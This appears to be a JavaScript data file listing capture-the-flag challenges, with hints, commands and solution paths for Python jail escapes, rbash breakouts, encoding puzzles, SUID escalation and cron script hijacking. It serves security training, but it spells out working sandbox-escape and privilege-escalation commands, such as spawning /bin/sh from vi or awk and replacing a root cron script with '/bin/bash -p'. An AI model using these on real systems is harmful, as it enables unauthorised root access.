export default [
  {
    id: "misc-pyjail",
    title: "Python Jailbreak",
    category: "misc",
    difficulty: "medium",
    points: 100,
    source: "picoCTF · pyjail",
    summary:
      "A Python jail filters keywords and builtins. Climb the object graph to reach os and read the flag.",
    skills: ["python", "privilege-escalation"],
    hint: "Every Python object knows its class; subclasses include useful file and process wrappers.",
    tools: [
      {
        name: "python3",
        cmd: "python3 -c \"print(().__class__.__base__.__subclasses__())\"",
        why: "Enumerates loaded classes; look for _wrap_close or subprocess.Popen.",
      },
      {
        name: "python3",
        cmd: "python3 -c \"print([c for c in ().__class__.__base__.__subclasses__() if 'warn' in c.__name__])\"",
        why: "A common route reaches os through warnings.catch_warnings.__init__.__globals__.",
      },
      {
        name: "breakpoint()",
        cmd: "breakpoint()  # then interact with pdb",
        why: "If not blocked, pdb gives you a Python prompt and often file access.",
      },
    ],
    path: [
      "Enumerate subclasses and find one whose globals import os.",
      "Traverse __init__.__globals__['os'] and call popen('cat flag.txt').",
      "If builtins are filtered, use object/type introspection instead.",
      "Read the flag and submit it.",
    ],
    flags: [
      "__subclasses__ — list loaded classes",
      "__globals__ — module namespace access",
      "popen('cat flag.txt').read() — command execution",
    ],
  },
  {
    id: "misc-restricted-shell",
    title: "Restricted Shell Breakout",
    category: "misc",
    difficulty: "easy",
    points: 70,
    source: "OverTheWire · Bandit",
    summary:
      "You land in rbash with a tiny PATH. Escape through an editor or interpreter and read the protected file.",
    skills: ["bash", "privilege-escalation"],
    hint: "Editors can spawn a shell: try vi, less, awk or find.",
    tools: [
      {
        name: "shell built-ins",
        cmd: "echo $PATH; compgen -c | sort -u | head -50",
        why: "See what the restricted PATH still exposes.",
      },
      {
        name: "vi",
        cmd: "vi -c ':!/bin/sh'",
        why: "The classic editor escape into a full shell.",
      },
      {
        name: "awk",
        cmd: "awk 'BEGIN {system(\"/bin/sh\")}'",
        why: "Works when editors are removed but awk survives.",
      },
    ],
    path: [
      "List available commands and PATH entries.",
      "Pick an interpreter or editor that can spawn a process.",
      "Escape to /bin/sh and read the protected file.",
      "Submit the flag.",
    ],
    flags: [
      "-c ':!/bin/sh' — run a shell command from vi",
      "BEGIN {system(...)} — execute a command from awk",
      "compgen -c — list available commands",
    ],
  },
  {
    id: "misc-encoding",
    title: "Encoding Matryoshka",
    category: "misc",
    difficulty: "easy",
    points: 50,
    source: "picoCTF · misc",
    summary:
      "The flag is wrapped in six layers of base64, hex, gzip and ROT13. Peel them in the right order.",
    skills: ["encoding", "python"],
    hint: "CyberChef Magic will guess the chain; verify each layer manually before trusting it.",
    tools: [
      {
        name: "CyberChef",
        cmd: "Paste the blob → Magic (Intensive mode)",
        why: "Suggests decoders and shows the intermediate outputs.",
      },
      {
        name: "shell",
        cmd: "base64 -d file | xxd -r -p | zlib-flate -uncompress",
        why: "A quick manual pipeline when the layers are obvious.",
      },
      {
        name: "python3",
        cmd: "python3 -c \"import base64; print(base64.b64decode(open('blob').read()))\"",
        why: "Scripted decoding for long or repeated layers.",
      },
    ],
    path: [
      "Recognise the alphabet/signature of each layer.",
      "Decode outermost first, checking printable output each time.",
      "Continue until the flag pattern appears.",
      "Submit the final plaintext.",
    ],
    flags: [
      "-d — decode base64",
      "-r -p — reverse hex dump in xxd",
      "-uncompress — zlib decompression",
    ],
  },
  {
    id: "misc-suid",
    title: "SUID Treasure Hunt",
    category: "misc",
    difficulty: "easy",
    points: 60,
    source: "TryHackMe · Linux privesc",
    summary:
      "A non-standard SUID binary is left on the box. Find it, match it to GTFOBins and become root.",
    skills: ["privesc", "bash"],
    hint: "Compare the SUID list to the standard OS set; the odd one out is the path.",
    tools: [
      {
        name: "find",
        cmd: "find / -perm -4000 -type f 2>/dev/null",
        why: "Lists every SUID root binary; focus on anything unusual.",
      },
      {
        name: "GTFOBins",
        cmd: "Search the binary name on gtfobins.github.io",
        why: "Provides the exact SUID exploitation command for common tools.",
      },
      {
        name: "getcap",
        cmd: "getcap -r / 2>/dev/null",
        why: "File capabilities can be an equivalent escalation path.",
      },
    ],
    path: [
      "Enumerate SUID (and capability) binaries.",
      "Identify the non-standard binary and confirm its owner is root.",
      "Use the GTFOBins SUID recipe to spawn a root shell.",
      "Read /root/flag.txt and submit it.",
    ],
    flags: [
      "-perm -4000 — match the SUID bit",
      "-type f — files only",
      "2>/dev/null — hide permission-denied noise",
      "-r — recursive capability scan",
    ],
  },
  {
    id: "misc-cron",
    title: "Cron Path Hijack",
    category: "misc",
    difficulty: "medium",
    points: 110,
    source: "TryHackMe · Linux privesc",
    summary:
      "A root cron job runs a script from a writable directory. Replace it or poison PATH and catch the root shell.",
    skills: ["privesc", "bash"],
    hint: "pspy shows the job without root. Check whether the script or its PATH is writable.",
    tools: [
      {
        name: "pspy",
        cmd: "./pspy64 -pf -i 1000",
        why: "Monitors process execution and reveals root cron commands.",
      },
      {
        name: "cat",
        cmd: "cat /etc/crontab /etc/cron.*/* 2>/dev/null",
        why: "Shows scheduled jobs and their working directories.",
      },
      {
        name: "bash",
        cmd: "echo '/bin/bash -p' > /writable/backup.sh",
        why: "If the job runs your script as root, -p preserves privileges.",
      },
    ],
    path: [
      "Enumerate cron jobs and watch process execution with pspy.",
      "Check permissions on the script and its parent directory.",
      "Replace the script with a root shell or reverse shell.",
      "Wait for the schedule, then read /root/flag.txt.",
    ],
    flags: [
      "-pf — print file system events and process commands",
      "-i 1000 — scan interval in milliseconds",
      "-p — privileged bash (keeps effective UID)",
    ],
  },
];
